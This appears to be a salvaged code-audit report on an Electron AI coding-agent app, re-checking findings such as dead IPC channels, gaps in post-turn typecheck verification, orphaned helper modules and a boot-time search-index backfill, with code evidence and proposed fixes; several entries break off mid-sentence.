# Durdurulan workflow — kurtarılan bulgular (2026-09-18)

Kaynak: wf_d3fe5cf4-716, kullanıcı tarafından Refute fazında durduruldu.
Verify ve Sweep tamamlanmıştı; Rank hiç çalışmadı. Salt-okunur koşu — kod değişmedi.

## 1) Açık bulguların yeniden doğrulaması (22)

### terminal-profiles-doorless — still-open  ·  low / efor small
**Etki:** Small and real, but it is a missing capability rather than a broken one. Every terminal tab opens the one shell `resolveShell`'s default branch picks. On Windows with Git for Windows installed that is always Git Bash: a user cannot open a `cmd.exe` tab (to run a `.bat`, or anything that needs Windows path semantics) or a PowerShell 7 tab, even though `buildBuiltinProfiles()` detected all of them at boot. On macOS/Linux every tab is `$SHELL` — no zsh-alongside-fish. Custom profiles are unreachable in a stronger sense: `terminal-profiles.json` can never be created, because `persistUserProfiles()` is only reached from `saveProfile`/`deleteProfile`, whose only callers are IPC handlers nothing invokes, so `userProfiles` is permanently `[]`. VSCode and Windows Terminal both hang a profile menu off the "+" button, so the gap is visible to anyone coming from either. Against that: the default is the *right* shell on every platform (the whole point of `agentShellDialect`, `manager.ts:214-227`, is that bash semantics are the house style), nothing is broken or wrong, no error is ever shown, and the feature's two doors were removed by hand seven weeks ago as part of a stated direction. The agent is unaffected — `execute_command` and `agentShellDialect()` use `resolveAgentShell`, not profiles. The only ongoing cost is waste: the constructor fires `void this.loadProfiles()` (`manager.ts:472`) on every boot, stat-ing 4-7 candidate shell paths whose results no code ever reads, plus ~130 dead lines in the manager, 3 IPC channels, 3 preload methods and 3 `host.ts` declarations that a future reader will assume are live.
**Kanıt:** BACKEND IS COMPLETE, exactly as claimed.

`src/main/ipc/terminal.ts:39-49` — all three channels are registered:
```
  ipcMain.handle(IPC.Terminal.ListProfiles, () => {
    return manager.getProfiles();
  });
  ipcMain.handle(IPC.Terminal.SaveProfile, (_e, profile: TerminalProfile) => {
    return manager.saveProfile(profile);
  });
  ipcMain.handle(IPC.Terminal.DeleteProfile, (_e, id: string) => {
    return manager.deleteProfile(id);
  });
```

`src/main/terminal/manager.ts:363-460` — `buildBuiltinProfiles()` detects Git Bash (`--login -i` + MSYSTEM/CHERE_INVOKING env), `builtin-cmd`, `builtin-powershell`, `builtin-pwsh` on Windows; `/bin/bash`, `/bin/zsh`, fish (both prefixes), `/bin/sh` a
**Çözüm taslağı:** Two honest ends; pick one, because the half-state is the only thing actually costing anything.

(a) Open the door. In `TerminalPanel.tsx`, call `window.api.terminal.listProfiles()` once on mount, hang a small menu off the existing Plus button (`:603-606`, `addTab` at `:244`) in the approved dropdown register — single `--bg-surface`, one hairline, primary-ink label — thread the chosen id through `TerminalView`'s props into the `create` call at `:1134`. `resolveShell` already does the rest; nothing in main changes. The profile *editor* (the old `settings/TerminalTab.tsx`) does not need to come back — detected built-ins cover every shell a user has, and `saveProfile`/`deleteProfile` can stay sh

### git-blame-wired-no-caller — partly-true  ·  none / efor small
**Etki:** Nobody loses anything. No user has ever had a path to this in the shipped Hub UI — the one door was a Monaco gutter decoration that died with the `editor/` directory on 2026-07-01, and the no-IDE-surfaces rule (MEMORY.md, feedback-no-ide-surfaces) says it is not coming back. The agent cannot reach it either: IPC is renderer-only and `git_blame` left the tool registry in the 118→16 cut.

Their claimed cost — reader time re-derived by every audit — is real but smaller than they say, because the question "is an uncalled invoke a bug here?" is answered in a test that runs on every `npm test`. The one measurable per-session cost is one line of the project brain: `.vellum/brain/symbols.md:2197` lists `BlameLineResult` among the symbols fed to the model. That is a line, not a finding.
**Kanıt:** REFUTATION ATTEMPTS THAT FAILED — their facts survive:

1. Hunted a missed caller four ways, found none.
   - `grep -rn "blameLine\|BlameLine\|blame-line\|blame_line" src/ e2e/ scripts/ bin/ resources/` → 13 lines, all declaration/import/doc, zero call sites.
   - Dynamic access: `grep -rn "git:blame" src/` → only the constant itself at src/shared/ipc-channels.ts:287 and a doc comment at src/shared/types.ts:1270. `IPC.Git[`, `api.git[`, `window.api[`, `Object.keys/values/entries(IPC` → all empty. No string-keyed door.
   - `grep -rn "blame" src/cli/` → empty. `grep -rn "porcelain" src/` → only src/main/ipc/git.ts:48,444 and the channel comment. No re-export, no barrel, no second spelling.
  
**Düzeltme notu:** The facts are right and I could not break them: the chain is complete across five files in three processes, and no renderer code calls `api.git.blameLine` by any spelling, static or dynamic. What is wrong is treating it as an open defect. `src/shared/ipc-wiring.test.ts` is the repo's own audit of exactly this rule, it passes for every assertion it makes about blame, and its comment at :238 states that an invoke with no caller is the tolerated case while a subscription with no listener is not. A 
**Çözüm taslağı:** Only if someone decides to close it, and it is a choice between two ends, not a bug fix:

DELETE (consistent with the no-IDE-surfaces rule): drop the handler and `parsePortcelain` from `registerGitHandlers` in src/main/ipc/git.ts, the `BlameLine` constant in src/shared/ipc-channels.ts, `BlameLineResult` in src/shared/types.ts, the `blameLine` bridge in src/preload/index.ts and its signature in src/renderer/src/lib/host.ts. All five in one commit or `ipc-wiring.test.ts`'s mirror assertions fail on the half-removal. Then re-run the brain index so `.vellum/brain/symbols.md` drops the entry.

OR BUILD THE DOOR in `RailEditorPane`: an `onDidChangeCursorPosition` idle timer into a `createDecoratio

### no-verify-before-completion — already-fixed  ·  low / efor small
**Etki:** On the ordinary desktop text turn — the overwhelming majority — nothing is lost. The model calls attempt_completion, the harness typechecks what the turn touched, and on failure the user gets a chip and the session picks itself back up for one automatic fix attempt. That is the exact behaviour the finding asked for.

What a user can still lose today is small and specific: a turn they started with a screenshot attached ships unverified and silent (hole a), and every CLI `vellum task` and background/fleet task ships unverified (hole b) — which matters because the fleet is where nobody is watching. Hole (c) is the one that misfires rather than omits: a user who opens another chat while the check runs gets "The project's typecheck does not pass after your last turn" injected into a conversation that never touched the code, with the attempt spent.
**Kanıt:** The tool stub the finding cites is real and unchanged — `src/main/tools/interaction.ts:65-67`: `async execute() { return { content: '(handled by agent core)' }; }`. But the agent core is no longer empty around it.

1. attempt_completion produces `end_turn`, and `end_turn` is gated three times before runLoop returns.
`src/main/agent/agent.ts:1996-1999`:
```
        if (terminalTool) {
          this.lastTurnEndedByTool = true;
          return terminalTool.name === 'ask_followup_question'
            ? 'awaiting_user'
```
`src/main/agent/agent.ts:1184-1198` — the harness runs the check itself, in-loop, before the turn is allowed to finish:
```
        if (
          stopReason === 'end_turn' 
**Düzeltme notu:** The claim was already overstated on the day it was written — `runPostTurnCheck` had been running the typecheck since 2026-08-17, it just died at the renderer. What was true, and is no longer, is that nothing fed the result back. Three residual holes remain, all narrow:

(a) `IPC.Chat.SendRichMessage` (`src/main/ipc/chat.ts:1337`) ends at `await a.sendRichMessage(...)` (:1348-1350) with no `runPostTurnCheck` call and no `autoFix.noteDispatch`. A turn sent with an image attachment (`src/renderer/s

### terminal-profiles-no-renderer-caller — partly-true  ·  low / efor small
**Etki:** Much less than they assessed, and different in kind. Their headline loss — "a user cannot open a cmd.exe tab or a PowerShell 7 tab" — is gone in the working tree: the caret beside "+" lists every detected shell and opening one launches it, with the session column now labelled by the profile name instead of three identical "Terminal"s. On this machine (Windows, Git for Windows present) that is Git Bash / Command Prompt / PowerShell / PowerShell 7.

Two real losses remain. First, Restart silently changes your shell: pick PowerShell, run something, hit Restart, and you are in Git Bash with the same tab label — the worst shape for this bug, because the label keeps asserting the old shell and the user's next pasted command fails for a reason the UI denies. It also fires on every tab after a renderer reload, where no tab carries a profileId at all. Second, custom profiles are still unreachable: no surface calls `saveProfile`/`deleteProfile`, so `terminal-profiles.json` is never created and you cannot add a shell the detector missed (a WSL distro, a Nushell, an ssh wrapper) — the detector never looked for WSL in the first place.

The agent is unaffected either way: `execute_command` and `agentShellDialect()` go through `resolveAgentShell`, not profiles.
**Kanıt:** REFUTED — the renderer calls it today.
`git show HEAD:src/renderer/src/components/terminal/TerminalPanel.tsx | grep -n "listProfiles\|profileId"` → empty (their reading). `git diff --stat` → `TerminalPanel.tsx | 93 ++++++++-`, `manager.ts | 16 ++-`, both unstaged. In the working tree:

`src/renderer/src/components/terminal/TerminalPanel.tsx:551-564`
```
    if (!started) return;
    void window.api.terminal
      .listProfiles()
      .then((list) => { if (!cancelled) setProfiles(list); })
      .catch(() => { /* no picker rather than a broken panel */ });
```
`:654-668` — a `ChevronDown` caret beside "+", gated `{profiles.length > 1 && (`, `title={tt('terminal.chooseShell')}`, `aria-haspopu
**Düzeltme notu:** Their verdict is right about HEAD and wrong about the repository today. They read the committed tree only; `git status` lists `src/renderer/src/components/terminal/TerminalPanel.tsx` and `src/main/terminal/manager.ts` as MODIFIED, and those uncommitted edits are the shell picker. Their three load-bearing facts are all false against the working tree: "zero hits in any .tsx", "`TerminalPanel.tsx:1134` … no profileId", and "the '+' new-tab button offers no shell choice."

Two further corrections. (
**Çözüm taslağı:** Two lines and one decision.

1. `TerminalPanel.tsx`, `restartTab`: pass the tab's shell through — `freshTab(t.profileId)` instead of `freshTab()`. That is the whole fix for the restart bug; the remount-by-new-key mechanism is already correct.
2. `TerminalPanel.tsx`, the reattach sweep (~:219): a reattached tab has no profileId to restore because main does not report one. Either add the launching `profileId` to `TerminalSessionMeta` in `shared/types.ts` and set it in `TerminalManager.create`, so a reload's tabs can restart into their own shell; or accept the loss and say so in the comment. The first is honest, costs one field, and makes `titles[]` and the shell agree after a reload.
3. Correc

### attempt-completion-unverified — partly-true  ·  medium / efor small
**Etki:** On the majority path — desktop, plain text, this TypeScript repo — very little is lost: the model claims done, the harness typechecks seconds later, and on failure the session picks itself back up once. What a user actually loses today: (1) press Stop mid-turn after the agent wrote a file with a type error and the agent immediately starts a new turn telling itself to fix it — the Stop button does not stop it, and the spend continues; (2) send a message with a screenshot attached and the turn ships unverified and silent, no chip, no handback; (3) open another chat while tsc runs — which takes tens of seconds on a repo this size — and "The project's typecheck does not pass after your last turn" is injected into a conversation that never touched code, the one automatic attempt spent on the wrong transcript, while the chat that actually broke gets nothing; (4) every fleet and CLI task finishes with an unverified claim of success, and that is precisely the surface with no human watching; (5) in a Python, Go, Rust or plain-JS workspace nothing is checked at all, so the original finding stands there unchanged.
**Kanıt:** WHAT I COULD NOT REFUTE (their case holds here):
- src/main/verify/runner.ts:35-43 — `const DEFAULT_CONFIG: VerifyConfig = { enabled: true, stages: [...], blockOnFail: true, autoStages: ['typecheck'] };` Typecheck really is the default auto-stage.
- src/main/verify/runner.ts:120-124 — `getAutoStages()` returns `requested.filter((s) => enabled.has(s))`, so the default survives to the caller.
- src/main/ipc/chat.ts:1199-1217 — the hand-back to the model is real and unconditional on provider/mode.
- Dating verified: `git blame -L 1199,1200 src/main/ipc/chat.ts` → `a75bba347 (kxrk0 2026-09-17)`.
- src/main/tools/interaction.ts:65-67 — stub confirmed unchanged: `async execute() { return { content
**Düzeltme notu:** The claim's literal sentence is still true and the fix they found is real but sits somewhere else. Nothing checks anything BEFORE attempt_completion ends the turn — by explicit design, stated in the code they quoted. What 2026-09-17 added is a POST-turn check: the model's "done" reaches the user unverified, the OS notification fires, and only then does tsc run; on failure the session dispatches a second, visible turn. On the desktop plain-text path in a TypeScript workspace that closes the subst
**Çözüm taslağı:** Four one-line wirings in src/main/ipc/chat.ts plus one in the renderer, none of which needs new machinery — every piece already exists and is tested. In runPostTurnCheck: pass the guard that is already written, `autoFix.claim({ checkedChatId: chatId, currentChatId })` at :1199. Add an abort gate — give Agent a public `wasAborted()` reading the existing private `abortRequested`, and return early from runPostTurnCheck when it is true. Call `void runPostTurnCheck(a, verify, mainWindow, currentChatId)` at the tail of the SendRichMessage handler (:1420), the same line the plain-text path already has. In ComposerStatusLine's TurnCheckChip, drop the event when `p.chatId !== activeChatId`. For the f

### markdown-fold-doorless — partly-true  ·  low / efor small
**Etki:** Nothing. No user loses a capability today: long answers render whole, which is exactly what the 2026-08-31 decision asked for, and the mini-TOC covers navigating them. The cost is carrying cost only — 70 lines of source and 61 lines of test that run on every `npm run test:web`, and, more expensively, two comments in a live file (AssistantBody.tsx:12-13 and :136) that describe folding behaviour which no longer exists. That is the trap: a reader chasing "the long-answer fold" finds a documented module, a passing test suite and a comment agreeing with them, and can spend a session wiring back a feature the user explicitly had removed. This is a deliberate shelf that was never swept, not a missing door.
**Kanıt:** The orphan half is confirmed. `src/renderer/src/lib/markdown-fold.ts:48` `export function foldMarkdown(text: string, headLines: number, tailLines: number): FoldedMarkdown | null` and `:15` `export interface FoldedMarkdown`. The only importer in the repo is its own test: `src/renderer/src/lib/markdown-fold.test.ts:2` `import { foldMarkdown } from './markdown-fold';`. A whole-tree grep for every export name plus the module specifier (`foldMarkdown|FoldedMarkdown|markdown-fold|hiddenCount`, `--include=*.ts,*.tsx,*.js,*.mjs,*.json,*.md`, node_modules and out/ excluded) returns only that file, that test, and the generated brain index `.vellum/brain/symbols.md:1924-1925`. The `hiddenCount` hits at
**Düzeltme notu:** markdown-fold.ts is not a feature that was written and never wired up. It is a spare part for a feature that was scrapped. Long-answer folding DID ship in AssistantBody (threshold 50 lines, head 20, tail 20) and was removed on purpose on 2026-08-31 in 5c23816c, with the rationale written into the commit: the fold hid the middle of every long answer — the part a walkthrough keeps its substance in — to save scrolling the reader was going to do anyway. markdown-fold.ts was written on 2026-08-15 as 
**Çözüm taslağı:** Delete `src/renderer/src/lib/markdown-fold.ts` and `markdown-fold.test.ts` outright (the repo's own rule: "No `// removed` markers — delete fully"). While there, fix the two stale comments in `src/renderer/src/components/message/AssistantBody.tsx` — the module header at :12-13 and the mini-TOC comment at :136 — which both still promise a long-text fold that 5c23816c removed. Optionally sweep `blockStartLines` out of `src/renderer/src/lib/markdown-stream.ts` and its test block, orphaned by the same commit; `splitMarkdownStable` in that file is live and must stay.

### fts-backfill-blocks-boot — still-open  ·  low / efor small
**Etki:** Nothing today, and less in the future than they projected. On this user's real database the block costs 4.15 ms per boot; 875 messages, 1.25 MB of content_blocks (the 76 MB file is free pages and vec_index). The recurring cost is linear, not quadratic: ~25 ms at 10k messages and ~150 ms at 50k, on a main thread that has already created the window. At the observed ~300 messages/month, 10k is roughly 2.5 years out and 50k is out of reach. The 6.4 s first-backfill figure that makes this look alarming cannot occur — it needs a messages table that predates the FTS table, and FTS has shipped inside the same migrate() since 2026-06-28. So: a real defect (a guard designed never to shut, a comment that states the opposite of what the code does, work that grows with history on a path that runs every launch), with no user who can feel it now and none plausibly in this product's lifetime.
**Kanıt:** MECHANISM — confirmed, could not refute.

`C:\Users\oguz\Desktop\vellum-tweaks\src\main\persistence\db.ts:51-59` — `getDb()` calls `migrate(dbInstance)` synchronously; `migrate()` ends in the backfill loop at `db.ts:164-200`:
```ts
  const ftsCount = (db.prepare('SELECT COUNT(*) AS n FROM messages_fts').get() as { n: number }).n;
  const msgCount = (db.prepare('SELECT COUNT(*) AS n FROM messages').get() as { n: number }).n;
  if (ftsCount < msgCount) {
      const BATCH = 500;
      for (;;) { const rows = selectMissing.all(BATCH); if (rows.length === 0) break; ... tx(rows); }
```
Boot path confirmed at `src\main\index.ts:733` (`const vecStore = new VectorStore(getDb());`), inside `app.whenR
**Çözüm taslağı:** In `migrate()` (src/main/persistence/db.ts), replace the count-comparison guard with a persisted watermark and collapse the loop into one statement. Store the highest message id ever mirrored (PRAGMA user_version is free, or a one-row meta table), skip the block entirely when it equals `MAX(id)` from messages — that is the O(1) boot check the counts can never be, because the two tables are documented as legitimately different lengths. When it lags, run a single `INSERT INTO messages_fts(rowid, chat_id, role, body) SELECT ... FROM messages WHERE id > :watermark` (one scan instead of ceil(n/500) scans), then advance the watermark. Dropping the BATCH loop also removes the reason the backfill mu

### llmaudit-blind-broadcast — still-open  ·  low / efor small
**Etki:** From the dark broadcast alone: nothing a user experiences. Main sends one small debounced metadata object per LLM request into a renderer with no listener; the numbers a user can actually see (Pulse ACTIVITY·60M card) arrive over a separate, working path (PulseAggregator's own onRecord subscription), so no information is lost — only a redundant IPC send is paid for.

What a user DOES lose sits one line over, and the claim understates it: there is no LLM audit viewer in the app at all. `/audit` is a visible slash command advertising "Open the LLM audit log settings tab", and it opens the Settings modal onto a BLANK content pane with no nav row selected, because 'llm-audit' is not a section id anywhere in Settings.tsx and App.tsx passes the string through unvalidated. For a privacy feature whose entire premise is "you can inspect every outbound request", the only surfaces left are `/audit-export` (dump JSON to clipboard) and `/audit-clear` (wipe it). A user who types `/audit` gets an empty panel and no error.
**Kanıt:** BRIDGE EXISTS — src/preload/index.ts:1442:
    onRecorded: (cb: (record: AuditLLMRequest) => void): (() => void) => {
      const handler = (_e: Electron.IpcRendererEvent, record: AuditLLMRequest): void => cb(record);
      ipcRenderer.on(IPC.LLMAudit.Recorded, handler);
      return () => ipcRenderer.off(IPC.LLMAudit.Recorded, handler);
    }
TYPED — src/renderer/src/lib/host.ts:656: "onRecorded(cb: (record: AuditLLMRequest) => void): () => void;"

NO SUBSCRIBER — whole-repo grep for `onRecorded` returns exactly 4 hits, none a caller: src/preload/index.ts:1442 (declaration), src/renderer/src/lib/host.ts:656 (type declaration), src/shared/ipc-wiring.test.ts:272 and :282 (the debt list). Grep
**Çözüm taslağı:** Subtractive, and the decision is "the inspector was shelved, so stop paying for its wiring":
1. Delete `onRecorded` from the `llmAudit` bridge in src/preload/index.ts and from `VellumCodeApi.llmAudit` in src/renderer/src/lib/host.ts.
2. Delete the debounce/broadcast block in `registerLLMAuditHandlers` (src/main/ipc/llm-audit.ts) — the timer, `pendingRecords`, `flushBroadcast`, the `auditLog.onRecord` tap and the `getWindow` parameter; update the one call site in src/main/index.ts:515. Retire `IPC.LLMAudit.Recorded` in src/shared/ipc-channels.ts.
3. Empty `KNOWN_DARK_BROADCASTS` in src/shared/ipc-wiring.test.ts so its exact-equality assertion now guards zero, and update the comment block abov

### no-write-retry — partly-true  ·  low / efor small
**Etki:** Nothing measurable is lost today. For the missing retry to cost a user anything, a local `fs.writeFile` would have to fail, with a message matching a network/rate-limit classifier, and succeed 500 ms later — a combination that essentially only EAGAIN satisfies. The common Windows case, an EBUSY lock from an editor or antivirus, would not be retried even if the gate were opened, because the classifier does not recognise it.

When a write does fail, the model receives `Failed to write <path>: <reason>` as an isError result (file-ops.ts:847-851) and re-issues the call; the stuck-detector allows three identical failures before aborting. The cost is one model turn, not a lost or corrupted edit. Against that, opening the gate would cost a second diff-approval modal for the same edit in ask/accept-edits mode.

This is a deliberate shelf that happens to carry an imprecise justification. The only thing a reader loses is being misled by the comment into thinking these tools have a partial-apply hazard they do not have.
**Kanıt:** The mechanism is exactly as claimed, and unchanged today.

src/main/agent/agent.ts:2199-2213 — the comment and the gate:
  /**
   * Run a tool, auto-retrying ONCE on a transient failure when the tool is
   * idempotent. ... Non-idempotent
   * tools (writes, shell) are never retried — a first attempt may have already
   * partially applied.
   */
  private async execWithTransientRetry(
    tool: Tool, input: Record<string, unknown>, ctx: ToolContext
  ): Promise<ToolResult> {
    const TRANSIENT_RETRY_MS = 500;
    const canRetry = isToolIdempotent(tool);

src/main/tools/tool-traits.ts:16-19, 37-39 — why a write is never `canRetry`:
  const SIDE_EFFECT_FREE_CAPS: ReadonlySet<ToolCapability> 
**Düzeltme notu:** Writes are indeed never retried, and that is correct behaviour — but for a different reason than the comment gives, and the claim's two supporting points are both false.

The real reason not to retry a write is that `requestDiffApproval` lives inside `execute()` (file-ops.ts:819, 1027) and the retry re-runs the whole body (agent.ts:2222, 2231), so a retry re-prompts the user to approve the same edit; plus `execute_command` (exec.ts:178, `capability: 'execute'`) shares the same gate and genuinely
**Çözüm taslağı:** Nothing functional to fix. If anything is worth doing, it is correcting the comment on `execWithTransientRetry` in src/main/agent/agent.ts (2199-2206) so it states the reason that actually holds: a retry re-enters `tool.execute`, which re-requests diff approval, and `execute_command` shares the gate — rather than a partial-application hazard that neither write tool has. Before any behavioural change, read `ToolMetricsStore.faultShapes` for `write_to_file` / `replace_in_file`; the fault shapes are already recorded and would show whether a transient write failure has ever actually occurred.

### session-sources-doorless — still-open  ·  low / efor small
**Etki:** Nothing. No user can reach this code and no user misses it — the "which files did the agent touch" question is answered by `TurnFilesCard` on every settled turn and by the rail's Changes tab for the session. The cost is entirely to the repo: 6 tests run on every `npm run test:web` against unreachable code, `npm run typecheck` compiles it, and the next reader (human or the agent itself) finds a plausible, tested, documented helper whose tool-name sets have been wrong since the registry cut — the failure mode is someone wiring it up and silently collecting nothing for two thirds of its cases.
**Kanıt:** **The claim's fact is confirmed: the only importer is the test.**

Whole-repo grep for both export names (`collectSources`, `SessionSource`), excluding `node_modules`/`.git`/`out`/`release`/`dist`:

```
./src/renderer/src/lib/session-sources.test.ts:2:import { collectSources } from './session-sources';
./src/renderer/src/lib/session-sources.ts:4:export interface SessionSource {
./src/renderer/src/lib/session-sources.ts:51:export function collectSources(...)
./.vellum/brain/symbols.md:1997-1998   (symbol index, not a caller)
```

No barrel re-export, no dynamic import, no other spelling. Nine hits, one is a test, two are the definitions, two are the brain's own symbol dump.

**The "pinned sum
**Düzeltme notu:** The claim is factually right but frames it as a missing door. It is not a feature awaiting a surface — it is debris. `PinnedSummary` was deliberately deleted on 2026-08-17 (`eb9206aa`) as "a surface nobody watched"; `session-sources.ts` is the collaborator that deletion missed, along with 77 i18n strings and ~180 lines of CSS. Nothing is waiting to be wired up; `TurnFilesCard` already ships the capability against the current tool registry.
**Çözüm taslağı:** Delete, don't wire. Remove `src/renderer/src/lib/session-sources.ts` and `session-sources.test.ts`; drop the 7 `psum.*` keys from each of the 11 `src/renderer/src/i18n/*.ts`; drop `globals.css:14918-15100` (the `.vlm-psum-*` and `.vlm-planpin-*` blocks, both orphaned by the same commit). No other file changes — nothing references any of it. If the session-wide sources list is ever wanted again, it is a `useChat.toolCalls` fold in the rail written against today's registry, not this one.

### semantic-index-no-yield-boot — partly-true  ·  low / efor small
**Etki:** Real but small, and nobody has reported it. For ~195ms at boot and again on every workspace switch (`main/index.ts:740-744` calls `runFullReindex` from `onWorkspaceChanged`), the main process serves no IPC reply — the renderer paints fine, being its own process, but anything it asks for in that window waits. A workspace switch is the worse of the two, because the user is watching when they click a project. It scales linearly with workspace size, so a 10k-file monorepo turns this into a ~1.5s deaf spell, and the measurement above is the warm-cache number for a run that happens cold. What the claim originally alleged — a stalling per-file walk — costs nothing, and their impact assessment was right about that part.
**Kanıt:** WHAT I COULD NOT BREAK (their core reading is right):

1. The per-file yield is unconditional. `src/main/index/pipeline.ts:163-199` — every path through the loop body hits `content = await fs.readFile(absPath, 'utf-8');` (line 174), `fs` being `node:fs/promises` (line 1), before the hash comparison at line 180. The only other exit is the `if (this.cancelled)` return at 164-167, which leaves the loop. There is no skip path that avoids the await. Confirmed by reading the whole file.

2. Boot does not await it. `src/main/index.ts:746-749` `void indexPipeline.runFullReindex();`.

3. The listing is async. `pipeline.ts:149` → `service.ts:311 async getAllFiles()` → `walkForAllFiles` (`service.ts:34
**Düzeltme notu:** The claim is right in shape and wrong in location. The per-file loop everyone argued about does breathe — once per file, unconditionally, on a real threadpool read. But there IS a non-yielding block in the boot index path, immediately before that loop: `pipeline.ts:151` resolves every workspace file through `WorkspaceService.resolvePath`, which does two `existsSync` + two `realpathSync.native` per call, synchronously, ~195ms for this repo's ~1,300 files and linear beyond that. So "never-true" is
**Çözüm taslağı:** In `IndexingPipeline.fullPass` (`src/main/index/pipeline.ts:150-152`): filter by extension BEFORE resolving, and join with `path.resolve(root, f.path)` instead of `workspace.resolvePath` — these paths came out of the workspace's own gitignore walk and are in-root by construction, so the symlink-escape re-check re-derives a fact already established. If that check is wanted here, the cheaper fix belongs in `canonicalize`'s caller, `WorkspaceService.resolvePath` (`src/main/workspace/service.ts:196`): memoize the root's canonical form against `currentRoot` instead of recomputing it on every call. That halves the syscalls for every file tool in the app, not just the index.

### transient-write-retry-gated-by-idempotency — partly-true  ·  low / efor small
**Etki:** Almost nothing, and the critic's "nothing measurable" is close but not exact. For the missing retry to cost anything, a write must fail with a message the network/rate-limit classifier recognises: EAGAIN, or ETIMEDOUT/ECONNRESET on a workspace hosted on a network share. When that happens the cost is larger than the critic said — the model gets only two real attempts at the identical call before the harness refuses the third (agent.ts:2396) and ends the loop on the fourth (agent.ts:2378), so a lock lasting a few seconds ends the turn rather than costing a roundtrip. The common Windows case (EBUSY from an editor or antivirus handle) is unaffected either way, because the classifier does not match it — flipping `idempotent` on the write tools would fix nothing and would add a second approval modal in `ask` mode. No edit is lost or corrupted. The one thing a reader loses is the comment: it names a partial-apply hazard these tools do not have, when the real reason (a re-applied SEARCH/REPLACE) is better.
**Kanıt:** I re-read every file they cite and tried to break each of their three points. Two survive; their closing paragraph and their impact wording do not.

WHAT I CONFIRMED (failed to refute them)
- Mechanism unchanged. src/main/agent/agent.ts:2199-2213 carries the comment verbatim ("Non-idempotent / tools (writes, shell) are never retried — a first attempt may have already / partially applied.") and `const canRetry = isToolIdempotent(tool);`. src/main/tools/tool-traits.ts:16-19,37-40 gates on `SIDE_EFFECT_FREE_CAPS = {'read','mcp-read'}`. file-ops.ts:640 and :889 both open `capability: 'write',` with no `idempotent`, so both are false. Sole call site: agent.ts:2686 `const r = await this.execWithTr
**Düzeltme notu:** The mechanism is real and unchanged, so "partly-true" stands — but for different reasons than either side gave. The claim's "no measurement" is simply false (agent.ts:2782-2804 → faultShapes → the brain's pitfalls doc, plus the 3-strike advisory at agent.ts:2736-2751). The critic's own closing is also wrong: the comment is not an unfounded justification. `replace_in_file` is non-idempotent under the trait's stated definition (tool-traits.ts:31-35) because re-running the same SEARCH/REPLACE after
**Çözüm taslağı:** Comment-only, in `execWithTransientRetry` (src/main/agent/agent.ts:2199-2206): restate the reason as non-idempotence of the INPUT ("re-running the same SEARCH/REPLACE is not a no-op") rather than partial application, and drop the "(writes, shell)" parenthetical that reads as a capability rule when the gate is `isToolIdempotent`'s explicit trait. If anyone ever wants the retry: it would have to fire before `ctx.requestDiffApproval` (file-ops.ts:819/:1027) inside the tools, not around `tool.execute`, and the classifier in tools/transient-error.ts would need EBUSY/EMFILE to help the failure that actually happens on Windows.

### update-plan-never-called — partly-true  ·  none / efor small
**Etki:** Nothing is lost. The capability is reachable in every mode and every agent (permission class `interact`→`read` is `allow` even in plan mode; `narrowToolsForAgent` keeps it for subagents), the loop reads it (`agent.ts:2846-2853` captures the list, `:820` feeds the recap, `:1129-1145` hands open steps back once via `buildPlanNudge`), and the dock renders it live and on replay. The audit's implied fix — "add prompt lines so the model reaches for it" — would be writing lines that are already there, and pushing the rate up on trivial chats is the one direction with a measured cost (16 plan calls for a five-step task is why "never twice in a row" was added to the description). The only thing genuinely wrong nearby is documentation: CLAUDE.md describes an `IPC.Plan.Get` / `ui_meta` scope `plan` persistence path that does not exist in the code.
**Kanıt:** I tried to break their verdict on five fronts. Four failed; one dented it.

**1. Prompt lines — confirmed, and I found a sixth site they missed.**
`src/main/agent/prompts/base.ts:151`:
```
'Use `update_plan` for a task with more than about three steps. Send the COMPLETE list each time, with one step `in_progress` and the rest `pending` or `completed`. Call it when a step actually changes state — never twice in a row, never to restate the list in prose.',
```
`taskManagement()` is the last entry of `preamble()` (`families.ts:68`), and `preamble()` opens all three families (`families.ts:89`, `:102`, `:119`). Working-block repeats at `families.ts:107` and `:124`. Self-check at `base.ts:203`. **
**Düzeltme notu:** The tool is called rarely — 9 of 444 tool_use blocks (2.0%), 2 of the 6 tool-using chats in the local database — so the audit's observation of three zero-plan traces is accurate and reproducible. But the cause it names is false and was false on its own date: every prompt family carries `taskManagement()` (`base.ts:151`, via `preamble()` at `families.ts:68` into all three families), two families repeat it in their working order, `TodoWrite` is aliased to it, and multi-step skills inject it. The r

### markdown-fold-orphan — partly-true  ·  low / efor small
**Etki:** No end user loses anything today: long answers render whole, which is what the 2026-08-31 decision asked for, and the mini-TOC navigates them. The cost is carrying cost, slightly larger than they counted — 70 lines of source, 61 lines of test on every `npm run test:web`, and ~62 lines of dead CSS shipped in every renderer bundle. The real exposure is to the next reader: three live comments (AssistantBody.tsx:12-13, :136, markdown-stream.ts:69-80) assert the fold exists, the git history contains a commit message asserting it was fixed, and this repo's own agent will serve `foldMarkdown` as a current symbol out of the project brain when a request names it. Someone chasing "the long-answer fold" finds a documented module, a green test suite, a commit that says it works, and three comments agreeing — and can spend a session re-wiring a feature the user explicitly had removed.
**Kanıt:** ORPHAN HALF — could not refute; I broke it three ways and it held.
1. Grep (mine, independent): only `src/renderer/src/lib/markdown-fold.test.ts:2` `import { foldMarkdown } from './markdown-fold';`, the module itself, and `.vellum/brain/symbols.md:1924-1925`. No barrel, no `export *`, no dynamic `import(` naming fold/markdown in the renderer.
2. `git log --all -S "foldMarkdown"` returns exactly one commit, `8416e086`, whose `--stat` is `markdown-fold.test.ts | 61 ++`, `markdown-fold.ts | 70 ++`, "2 files changed, 131 insertions(+)".
3. NEW — the shipped bundle proves it. `out/renderer/assets/index-Kzw6fMel.js.map` carries 527 sources; `markdown-stream.ts`, `AssistantBody.tsx` and `UserMessag
**Düzeltme notu:** Two corrections to their account, neither of which flips the verdict.

(1) Not a deliberate shelf. `8416e086` is a fix commit whose message claims the fence-aware split had landed while its diff is two new files and no call-site change; the call site it names still held the raw `lines.slice()` at that very commit. The right description is "a fix written, tested, announced and never connected", not "a deliberate shelf that was never swept". The distinction matters because it tells you where to lo
**Çözüm taslağı:** Delete `src/renderer/src/lib/markdown-fold.ts` and `markdown-fold.test.ts` outright. Delete the dead rule block `globals.css:13417-13485` (`.vlm-assistant-collapse-fold*`, `.vlm-assistant-collapse-trigger`). Fix the three comments that describe the removed feature: `AssistantBody.tsx:12-13` (drop "long-text fold" from the file header), `AssistantBody.tsx:136` (drop "(expanding a folded long turn first)"), `markdown-stream.ts:69-80` (rewrite `blockStartLines`' rationale, which currently justifies it by a fold that no longer exists). `blockStartLines` itself is a separate judgement — same orphan status, but it is a general-purpose primitive, so either delete it with its 7 tests or leave it wit

